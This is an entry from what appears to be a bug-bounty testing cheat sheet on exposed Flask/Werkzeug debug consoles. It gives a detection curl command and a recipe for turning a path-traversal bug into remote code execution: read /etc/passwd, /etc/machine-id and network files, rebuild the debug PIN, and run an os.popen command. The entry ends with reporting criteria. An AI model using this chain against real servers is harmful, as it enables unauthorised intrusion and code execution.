### Flask / Werkzeug Debug Console (PIN Regeneration)

**Fingerprint:** `Server: Werkzeug/...` header, an interactive traceback page on error, or `/console` returning a PIN prompt — means `debug=True` shipped to prod.

```bash
# Detection — does the debug console exist?
curl -s "https://target.com/console" | grep -i 'pin\|werkzeug\|interactive'
# Trigger a traceback to confirm debug mode (any 500-inducing input)
```

**Exploit (Critical, RCE) — regenerate the PIN when you also have an LFI / path traversal:**
The PIN is deterministic from local files. With an LFI primitive (see Path Traversal payloads) read the six inputs, then reproduce the PIN offline:
```bash
# Leak the PIN ingredients via LFI:
#   username       -> /etc/passwd (the user running the app, e.g. www-data)
#   modname        -> usually 'flask.app'
#   appname        -> usually 'Flask'
#   app file path  -> .../site-packages/flask/app.py   (from the traceback)
#   MAC (decimal)  -> /sys/class/net/eth0/address  -> int(mac.replace(':',''),16)
#   machine-id     -> /etc/machine-id  (+ /proc/self/cgroup docker id if containerized)
# Feed all six into the public Werkzeug PIN algorithm, submit at /console -> Python REPL:
#   __import__('os').popen('id').read()
```

> **Submittable:** code execution in the console (proves debug-prod + PIN broken). Even debug=True alone with the interactive traceback is a reportable info-leak (source + local vars + env). **N/A:** generic 500 page with no interactive traceback.

---

